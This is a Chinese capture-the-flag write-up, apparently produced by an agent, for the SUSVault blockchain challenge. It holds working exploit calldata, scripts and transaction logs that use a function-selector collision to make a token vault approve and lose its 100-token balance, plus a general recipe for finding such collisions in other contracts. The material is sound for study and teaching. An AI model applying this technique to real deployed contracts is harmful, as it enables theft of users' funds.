# SUSCTF@2026 正赛 274 «SUSVault»（BlockChain/Medium 600）完整题解

**flag：`susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}`**

- 来源：真机容器 `GET /flag` → `200 {"solved": true, "flag": "susctf{...}"}`（84 字符，`container_rpc.log:225`）
- 交叉复核：与工作区台账 `flag-ledger.md` 里 274 那一行**逐字 byte-identical**（`extract_flag.py` → `flag_verify.log`：`byte-identical : True`）
- 平台状态：主控提交到账 **589 分**（主控告知，WP 只记事实）
- 出题人：zysgmzb

## 0. 一句话
`SUSVault.checkAccountValidation()` 对「自定义账户」调的 5 个 `check_*` 函数，其 **4 字节选择器恰好全部等于 ERC20 的函数选择器**
（`name/symbol/decimals/approve/balanceOf`）。于是**根本不用写账户合约** —— 把 account 填成 **SUS Token 自己的地址**，
金库就会亲自执行 `token.approve(player, 2**160-1)`，把**自己（金库）**名下 100 ether 的额度授给选手；
再 `token.transferFrom(vault, player, 100e18)` 一次清空，判据成立，`/flag` 出旗。

## 1. 题面与原样附件

**题面原文**（`exp/seusus-ctf/chal/9/274-SUSVault/题面.md`）：

> 神秘的SUS金库居然让自定义账户持资，就是检查有点繁琐...
>
> 出题人：zysgmzb

**附件**：`exp/seusus-ctf/chal/9/274-SUSVault/SUSVault_attachment.zip`（13,608 B）
解包到 `exp/seusus-ctf/274-SUSVault/src/SUSVault/`：

```
src/SUSVault.sol      69 行  ← 题目本体（金库）
src/Setup.sol         23 行  ← 部署器 + 判据
src/SUSToken.sol      10 行  ← OZ ERC20 标准币（mint 100 ether 给 Setup）
src/MiniAccount.sol   34 行  ← 诱导用的「自定义账户」模板（末尾一句 // your function...）
interface/{IAccount.sol, ISUSVault.sol}
openzeppelin/contracts/…      ← 原版 OZ ERC20 **v5.5.0**（已逐行核对，无改动）
```

**判据**（`Setup.sol`）：

```solidity
constructor() {
    token = new SUSToken(100 ether);              // 全部 100 ether mint 给 Setup
    vault = new SUSVault(IERC20(address(token))); // admin = Setup 自身（new 的 msg.sender）
    token.transfer(address(vault), 100 ether);    // 100 ether 全进金库
}
function isSolved() external view returns (bool) {
    return token.balanceOf(address(vault)) == 0;  // 金库代币余额归零
}
```

**漏洞面**（`SUSVault.sol`）：

```solidity
function checkAccountValidation(address account, uint256 param1, address param2, uint256 param3) internal {
    require(account != address(0), "account is zero address");
    IAccount target = IAccount(account);
    target.check_758943514();
    target.check_2014310915();
    target.check_2649843279();
    require(target.check_6476550127(param1, param2), "check_6476550127 failed");
    require(target.check_7007751896(param3) == 0, "check_7007751896 failed");
}
function register(address account, uint256 param1, address param2, uint256 param3) external {
    require(!registered[account], "account already registered");
    checkAccountValidation(account, param1, param2, param3);   // ← account 与 3 个参数全由攻击者给
    registered[account] = true;
}
```

**容器真值**（2026-10-16 真机，`container_rpc.log`）：镜像 `susvault:ret.sh.cn/shadowed:latest`，8080/http，
链是**容器内 anvil**（`web3_clientVersion` → `anvil/v1.5.0`），`chainId = 0x7a6a = 31338`，选手 EOA 0.01 ETH 付 gas；
`GET /instance` 给出 `rpc_path=/rpc/<id>`（**JSON-RPC 与页面同端口 8080，不用另开隧道**）、
`target_address=0x96B6Bf20b676D3Ef542D92d59b2671E24f817444`、`token_address=0x5731F09924164D2a566Cc252A69F93AFEBc0A063`、
`player_address=0xB69a33A6BBAA4ae567693B9fbEDE62516e309637`。

## 2. 漏洞定性：函数选择器碰撞（"检查繁琐"= 5 个选择器全是 ERC20 的）

`exp/seusus-ctf/274-SUSVault/sel_check.py` 把两个集合选择器各算一遍求交：

| 金库调用的函数 | `keccak256(sig)[:4]` | 撞上的 ERC20 函数 |
|---|---|---|
| `check_758943514()` | `0x06fdde03` | `name()` |
| `check_2014310915()` | `0x95d89b41` | `symbol()` |
| `check_2649843279()` | `0x313ce567` | `decimals()` |
| **`check_6476550127(uint256,address)`** | **`0x095ea7b3`** | **`approve(address,uint256)`** ← 杀招 |
| `check_7007751896(uint256)` | `0x70a08231` | `balanceOf(address)` |

EVM 分派只看 4 字节选择器，Solidity 高层调用**不校验 calldata 长度**、也不要求返回值数量匹配
（无返回值的调用直接忽略 returndata），所以 `account = address(token)` 时，金库眼里的 5 个「检查」在 token 那边就是 5 次正常 ERC20 调用：

```
register(account = address(token), param1 = player, param2 = 2**160-1, param3 = 0)
   │ vault → token.name()                        返回值被忽略                 ✓
   │ vault → token.symbol()                      返回值被忽略                 ✓
   │ vault → token.decimals()                    返回值被忽略                 ✓
   │ vault → token.approve(param1, param2)   ==  approve(player, 2**160-1)
   │        msg.sender 是**金库自己** ⇒ allowance[vault][player] = 2**160-1    ✓（require 收 true）
   └ vault → token.balanceOf(address(param3=0)) = 0 ⇒ require(== 0)           ✓
token.transferFrom(vault, player, 100e18)   ⇒ 金库清零 ⇒ isSolved() == true
```

`check_2649843279()` 里那句「`vault == msg.sender`」的检查只存在于 `MiniAccount.sol` 里（即自己写账户才需要过）；
把 account 设成 token 时压根不经过那段代码 —— 这正是题面「检查有点繁琐」的反讽。

## 3. 完整利用步骤（可照抄）

### 3.1 两条路：本地复现 / 真机

**本地复现（不依赖容器，验机制）**

```powershell
# 环境：solc 0.8.28 由 py-solc-x 装，链用 py-evm（eth-tester）
& D:\AI\dsh\ctf-venv\Scripts\python.exe exp\seusus-ctf\274-SUSVault\local_verify.py     # → LOCAL VERIFY: PASS
& D:\AI\dsh\ctf-venv\Scripts\python.exe exp\seusus-ctf\274-SUSVault\verify_prod_path.py # → PROD-PATH VERIFY: PASS（签名裸交易路径）
```

**真机（容器）**

```powershell
# ① 开隧道（主控侧）：把容器 8080 桥到本地 18080
node exp\mcp-browser\wsrx-lite.mjs <traffic> 8080 18080
# ② 一把梭（读 /instance → 需要就 POST /environment/start → 两笔交易 → GET /flag）
& D:\AI\dsh\ctf-venv\Scripts\python.exe exp\seusus-ctf\274-SUSVault\solve_direct.py
```

> 真机上实际生效的是 `solve_direct.py`：容器 `target_address` **是 SUSVault 本体而不是 Setup**
> （对 target 调 `vault()`(0xfbfa77cf) 回 `{"code":3,"message":"execution reverted","data":"0x"}`，
> 调 `token()`(0xfc0c546a) 正常 → 说明没有 Setup 包装，直接对 vault 打），
> 所以跳过 `exploit.py` 里「Setup → vault()」那段探针。

### 3.2 两笔交易的关键参数（手拼 calldata，绕开客户端 ABI 校验）

```python
from eth_utils import keccak
sig = lambda s: keccak(text=s)[:4]
w   = lambda x: int(x).to_bytes(32, "big")
ALLOW = 2**160 - 1        # = 1461501637330902918203684832716283019655932542975

# TX1 → to = vault
data1 = sig("register(address,uint256,address,uint256)") \
        + w(token) + w(player) + w(ALLOW) + w(0)
# TX2 → to = token
data2 = sig("transferFrom(address,address,uint256)") \
        + w(vault) + w(player) + w(100 * 10**18)
```

真机解码出来的实际 calldata（`decode_real_tx.py` / `decode_real_tx.log`，从 `container_rpc.log` 的 `eth_sendRawTransaction` 里取）：

```
TX1 selector = 0x81f5fe7b  register(address,uint256,address,uint256)
    arg0 = 0x…5731f09924164d2a566cc252a69f93afebc0a063   (token_address)
    arg1 = 0x…b69a33a6bbaa4ae567693b9fbede62516e309637   (player = 收额度的人)
    arg2 = 0x…00000000ffffffffffffffffffffffffffffffffffffffff  = 1461501637330902918203684832716283019655932542975  (2**160-1)
    arg3 = 0
TX2 selector = 0x23b872dd  transferFrom(address,address,uint256)
    arg0 = 0x…96b6bf20b676d3ef542d92d59b2671e24f817444   (vault = 被扣钱的人)
    arg1 = 0x…b69a33a6bbaa4ae567693b9fbede62516e309637   (player)
    arg2 = 0x…056bc75e2d63100000 = 100000000000000000000 = 100e18
```

### 3.3 为什么必须 `2**160-1` 而不能传 `uint256.max`（本题唯一的坑）

`register(address account, uint256 param1, address param2, uint256 param3)` 的 **`param2` 声明成 `address`**，
solc 的 ABI 解码器**会校验地址高 96 位为 0**。传 `type(uint256).max`（`0xff…ff`，32 字节全 1）时，
**金库自己的 dispatcher 就先 revert 了**，得到的是一个**没有 reason、data 为 `0x` 的空 revert**，
gasUsed 只有 24600（≈ 21000 固有 + 76 个非零字节 calldata 1216 + 224 零字节 + 一次冷 SLOAD 2100），
看起来"一进函数就炸"，极易误判成业务检查不过。而 `param2` 的值最终会作为 `approve(_, value)` 的 **value**，
所以额度上界只能是 `2**160-1`（≈1.46e48，**仍然 ≫ 100 ether**，完全够用）。

## 4. 证据链

### 4.1 本地：py-evm 真链端到端（`local_verify.log`）

```
[+] compiled Setup, bytecode 13572 bytes
[*] Setup @ 0xF2E246BB76DF876Cef8b38ae84130F4F55De395b  status=1
[*] token=0x4F9DA333DCf4E5A53772791B95c161B2FC041859
[*] vault=0xb839d80aC52E8Cba9fD27AdBA645231dF6839949
[*] vault.admin=0xF2E246BB76DF876Cef8b38ae84130F4F55De395b (Setup=0xF2E246BB76DF876Cef8b38ae84130F4F55De395b)
[*] vault SUS = 100.0 ether ; isSolved=False
[*] TX1 register(token) status=1 gas=86050
[+] allowance[vault][attacker] = 1461501637330902918203684832716283019655932542975  (2**160-1=…)
[*] registered[token] = True
[*] TX2 drain status=1 gas=53626
[*] vault SUS after = 0
[*] attacker SUS    = 100.0 ether
[*] isSolved        = True
[+] LOCAL VERIFY: PASS
```

### 4.2 生产代码路径：真实签名的裸交易（`verify_prod_path.log`）

```
[*] fresh player 0x8C1bc39Cf2bE1dc87aFBd46c7b5b8A9863A538b0 pk bc03…ef22
[*] TX1 calldata = 0x81f5fe7b…5731f099…（token）…8c1bc39c…（player）…0000ffffffffffffffffffffffffffffffffffffffff（2**160-1）…0
[+] register(token)        tx=64dbc58d67ba248689a5cacd1c08e57113cd4a7452c794f38574c19f6eaec426 status=1 gasUsed=86050
[+] allowance[vault][player] = 1461501637330902918203684832716283019655932542975
[+] drain vault            tx=7f483b03143a9f15323a8bece2498480329c178308d9da5f82ebedf7435dbaef status=1 gasUsed=53626
[*] isSolved (after)    = True
[+] PROD-PATH VERIFY: PASS
```

### 4.3 第二套独立 EVM（foundry anvil 1.8.5）+ `cast` 独立复核（`anvil_rehearsal.log`）

```
[*] rpc=http://127.0.0.1:18545 chainId=31337
SETUP=0x5FbDB2315678afecb367f032d93F642f64180aa3  TOKEN=0xa16E02E87b7454126E5E10d957A927A7F5B5d2be
VAULT=0xB7A5bd0345EF1Cc5E66bf61BdeC17D2461fBd968  VAULT_BALANCE=100000000000000000000
[+] register(token)        tx=674bab59e072c05d679b70e6cdaf90df84a188992c6340b33518246c82e655fd status=1 gasUsed=86050
[+] allowance[vault][player] = 1461501637330902918203684832716283019655932542975
[+] drain vault            tx=25aa5caa044dcceb1f1688c16b827b02cbc03b60e777a98660227e46d0e0694f status=1 gasUsed=53626
[*] vault balance after = 0
[*] player balance      = 100000000000000000000 (100.0 ether)
[*] isSolved (after)    = True
=== cast 独立核验 ===
$ cast call 0x5FbDB2315678afecb367f032d93F642f64180aa3 "isSolved()(bool)" --rpc-url http://127.0.0.1:18545
true
$ cast call 0xa16E02E87b7454126E5E10d957A927A7F5B5d2be "balanceOf(address)(uint256)" 0xB7A5bd0345EF1Cc5E66bf61BdeC17D2461fBd968 --rpc-url …
0
```

### 4.4 真机容器（铁证，全在 `container_rpc.log`；节点 `anvil/v1.5.0`，chainId 31338）

```
### GET /instance      RES 200 {"state": "idle", "instance": null}
### POST /environment/start
                       RES 202 {"state": "starting", "instance": null}
### GET /instance      RES 200 {"state": "running", "instance": {"rpc_path": "/rpc/ue_q6uAU06PrjxBmDch-CoD0UG2MllEA",
                                "target_address": "0x96B6Bf20b676D3Ef542D92d59b2671E24f817444", …}}
```

| 步骤 | 真机回显（逐字摘） | 位置 |
|---|---|---|
| 起手余额 | `eth_call balanceOf(vault)`(0x70a08231) → `0x…056bc75e2d63100000` = **100e18** | `container_rpc.log:34 号调用` |
| TX1 哈希 | `0xd78d79a1291effcee8dfbdd83a40f938a61bbb3da4e0e8ed017dbe4e746138c7` | 同上 |
| TX1 收据 | `{"type": "0x2", "status": "0x1", "cumulativeGasUsed": "0x14565"`(**83301**)`, "logs":[{"address":"0x5731…a063","topics":["0x8c5be1e5…` = **Approval 事件** | 同上 |
| **额度到手** | `eth_call allowance(vault, player)`(0xdd62ed3e) → `0x000000000000000000000000ffffffffffffffffffffffffffffffffffffffff` = **2**160-1 = 1461501637330902918203684832716283019655932542975** | 同上 |
| TX2 哈希 | `0xb84a2aa50042ddc27ae9623f89f3d5777187e7c4f4b6b3005dee0f95e93aade4` | 同上 |
| TX2 收据 | `{"type": "0x2", "status": "0x1", "cumulativeGasUsed": "0xce85"`(**52869**)`, "topics":["0xddf252ad…` = **Transfer 事件** | 同上 |
| 收尾余额 | `balanceOf(vault)` → `0x0000000000000000000000000000000000000000000000000000000000000000`；`balanceOf(player)` → `0x…056bc75e2d63100000` = **100e18** | 同上 |
| **出旗** | `### GET /flag` → `RES 200 {"solved": true, "flag": "susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}"}` | `container_rpc.log:225` |

**flag 逐字核验**（`extract_flag.py` / `flag_verify.log`）：

```
来源① container_rpc.log  : 'susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}'
            len          : 84
            solved       : True
来源② 工作区 flag-ledger : 'susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}'
byte-identical           : True
```

顺带一提：**flag 明文本身就是这题的提示**——`tR@N5FEr(ADdrE5s,u1ntZ56)`（`transfer(address,uint256)`）
和 `owner(uint256,uint256)` 都是函数签名形态，正对「选择器碰撞」这个考点。

## 5. 踩坑与死路（这部分最值钱）

### 5.1 选择器碰撞是怎么发现的
1. 先按常规读题：判据是「金库代币余额归零」，出金口只有 `withdraw`（要 `balances[msg.sender]`）、
   `HelpWithdraw`（要 `msg.sender == admin`）、`changeAdmin`（要 admin）。
2. 把「谁能写 `balances`」查清：只有 `deposit`，而 `deposit` 要 `token.transferFrom(msg.sender, …)` 真转账 ——
   而**全世界只有金库持有那 100 ether**（`totalSupply` 全在金库）。⇒ **`withdraw`/`deposit` 这条线恒不可达**，
   不用试。`admin` 是 `Setup` 合约自身（`new SUSVault` 里 `msg.sender` 是 Setup，不是部署者 EOA），
   而 `Setup` 没有任何函数会去调 `HelpWithdraw` ⇒ **admin 两条线也恒不可达**。
3. 剩下的唯一可编程点就是 `checkAccountValidation` 里那 5 个固定选择器的外部调用 ⇒ 算选择器：
   把题目里**所有**被调签名 + **ERC20/ERC721 标准函数表**各做一次 `keccak256(sig)[:4]` 求交（`sel_check.py`），
   一眼看到 `check_6476550127(uint256,address)` = `0x095ea7b3` = **`approve(address,uint256)`**。
4. 到这一刻「自定义账户」的真相就定了：**账户 = token 自己的地址**，让金库自己 approve 自己名下的钱。

### 5.2 `uint256.max` 空 revert 的定位过程（最费时间的一步）
- 现象：`register(token, player, uint256.max, 0)` → `execution reverted: b''`（**无 reason**），
  tx `status=0 gasUsed=24600`，看 gas 像"刚进函数就炸"，第一反应会怀疑「是不是 token 上没有那些 check 函数」。
- 先排除被调方：`mock_bisect.py` 部署 `MockAccount`，用**低级 call** 逐条把 5 个碰撞选择器打到 token 上并记录
  `(ok, ret)`（`mock_bisect.log`）：`name/symbol/decimals/approve/balanceOf` **全部 `ok=1`**，
  `approve` 还回了 `…0001`（true）。⇒ **callee 侧没有问题，token 完全吃这套 calldata**。
- 再隔离参数：`diag.py` 做对照（`diag.log`）——
  `register ABI(token,atk,0x0,0)` → **`status=1 gasUsed=65910`（能过！）**；
  `register 手写(token,atk,MAX,0)` → `status=0 gasUsed=24600`。
  两者只差 `param2` ⇒ 问题在 **`param2` 的编码**：它是 `address` 类型，`uint256.max` 高 96 位非 0，
  **solc 的 ABI 解码器直接 revert**（回头算 gas：24600 ≈ 固有 22440 + 一次冷 SLOAD 2100，确实还没走到外部调用）。
- 改成 `2**160-1` → `local_verify.log` 立刻 PASS。
- **教训**：EVM 合约题里遇到「无 reason 的空 revert + gasUsed 只够一两次 SLOAD」，先怀疑**入口 ABI 解码**
  （尤其 `address` 型参数高 96 位、`bytes` 偏移、数组长度），不要去猜业务 `require`。

### 5.3 排掉的其它方向（都写在死路库）
- **真写一个自定义账户**（`MiniAccount.sol` 的 `// your function...` 诱导）：不需要。account 填 token 地址即可；
  自己写的账户只是把 5 个 check 老老实实实现一遍，对拿钱毫无帮助。
- **`deposit`/`withdraw` 组合**：见 5.1 第 2 步 —— 攻击者没有币，`balances` 永远写不进非零值。
- **`HelpWithdraw`（不扣 `balances`，看起来像"可重复提款"经典洞）+ `changeAdmin`**：`admin` = Setup 合约，
  这两条都是死代码，别围着它们转。
- **注册一个 EOA**：`check_6476550127` 需要返回 `bool true`、`check_7007751896` 需要返回 `0`，
  EOA 没有代码 ⇒ 返回值拿不到。（`local_verify.py` 里那个"负向对照"当时**判据写错了**：
  eth-tester 对 `status=0` 不抛异常，我没查 status 就打出了"意外成功"，
  所以它**不算结论**，在此更正。）
- **容器侧误判**：真机 `target_address` **不是 Setup 而是 SUSVault 本体** ——
  第一次跑通用版 `solve_container.py` 时它按本地假设去调 `vault()`(0xfbfa77cf)，
  真机回 `{"code":3,"message":"execution reverted","data":"0x"}`（`container_rpc.log`）。
  正确做法：直接对 `target_address` 打（它自己就有 `token()`/`balanceOf`/`isRegistered`）。
- **flag 抽取的自我打脸**：写 `extract_flag.py` 做「两份来源逐字对撞」时，
  第一版正则写成 `` `(susctf\{[^}`]+)\} ``，**捕获组把结尾的 `}` 漏掉了**，
  于是"两来源不一致"报警。是逐字比对当场抓住我自己，而不是 flag 有问题 ——
  **结论：兜底校验必须做 byte 级比较，正则本身也要被校验。**

## 6. 可复用手法：函数选择器碰撞（EVM 通用检测步骤）

**触发信号**：合约里出现一串**名字毫无意义、带大数字**的外部调用（`check_<digits>(...)`），
注释还写着"确保对方是合法合约、不是恶意合约"；且**参数完全由外部/攻击者提供**。
看到「固定 4 字节选择器 + 攻击者可控参数」，就该算选择器。

1. **列出两个集合的签名**：① 目标合约里**所有**被 `target.xxx(...)` 调用的签名；
   ② 对方可能是什么（ERC20 / ERC721 / ERC1155 / WETH / 常见自定义接口 / 被信任合约的全部函数）。
2. **各自算 `keccak256(sig)[:4]` 求交**：
   ```python
   from eth_utils import keccak
   sel = lambda s: keccak(text=s)[:4].hex()
   ```
   撞上**有状态**函数（`approve`/`transfer`/`transferFrom`/`mint`/`burn`/`upgradeTo`/`initialize`）才是可利用的；
   撞上 `view` 函数（`name`/`symbol`/`decimals`/`balanceOf`/`totalSupply`）通常只是"顺手过检查"。
3. **判断 msg.sender 是谁**：`caller.check_x(args)` 里 `caller` 就是 msg.sender。
   本题 `vault.check_6476550127(param1,param2)` → token 侧 `approve` 的 owner 是**金库自己**，
   于是攻击者白拿对金库余额的额度。**这一步决定"谁的钱被授权"**，别漏。
4. **按被撞函数的 ABI 重排参数**：`check_6476550127(uint256 p1, address p2)` → `approve(address=p1, uint256=p2)`；
   注意**调用方声明的类型会参与入口 ABI 校验**（本题 `p2` 是 `address` ⇒ 上限 `2**160-1`）。
5. **低层手拼 calldata**（`sel + word(a) + word(b)…`）绕开客户端 ABI 校验，直接发原始交易。
6. 收尾走标准代币接口：`transferFrom(victim, attacker, balanceOf(victim))`。

**同族考点**（换个马甲照样用）：ERC-4337 自定义账户的 `validateUserOp`、多签 `isValidSignature`、
hook / callback 校验、keeper/relayer 权限检查 —— 只要出现「**固定签名外部调用 + 攻击者可控目标/参数**」，
第一件事就是**把两边签名都算成选择器做交集**。选择器与 solc 版本、优化开关、`--via-ir` 无关，跨版本稳定。

## 7. 结论

**这题的"自定义账户"不是让你写账户，而是让你把账户指成 token 自己**：5 个 `check_*` 的选择器
恰好是 ERC20 的 `name/symbol/decimals/approve/balanceOf`，金库于是亲手把 100 ether 的额度
`approve` 给了选手（真机回显 `allowance = 2**160-1`、tx `0xd78d79a1…` 里带 Approval 事件），
`transferFrom` 一次清空（tx `b84a2aa5…`，vault 余额 `0x0`、选手 100e18），`GET /flag` 回
`susctf{h0W-@6oUT-tR@N5FEr(ADdrE5s,u1ntZ56)_and-w0rKmyDlrEFulowner(uint256,uint256)0}`。

**产物**：`exp/seusus-ctf/274-SUSVault/`
`solve_direct.py`（真机一键）· `local_verify.py` / `verify_prod_path.py`（本地两路复现）· `anvil_deploy.py`（anvil 部署）·
`sel_check.py`（选择器对撞）· `mock_bisect.py`（逐条验证被撞选择器）· `diag.py`（定位 ABI 解码坑）·
`extract_flag.py`（flag 双来源逐字复核）· `decode_real_tx.py`（真机 calldata 解码）·
`container_rpc.log`（真机 RPC 铁证）· 日志 `local_verify.log` / `verify_prod_path.log` / `anvil_rehearsal.log` /
`mock_bisect.log` / `diag.log` / `flag_verify.log` · 假容器彩排产物隔离在 `mock_artifacts/`（内含占位假 flag，已标注）。

**手法/死路已沉淀**：`kb\own\手法库.md`「函数选择器碰撞」条 · `kb\own\死路库.md` 同名条。
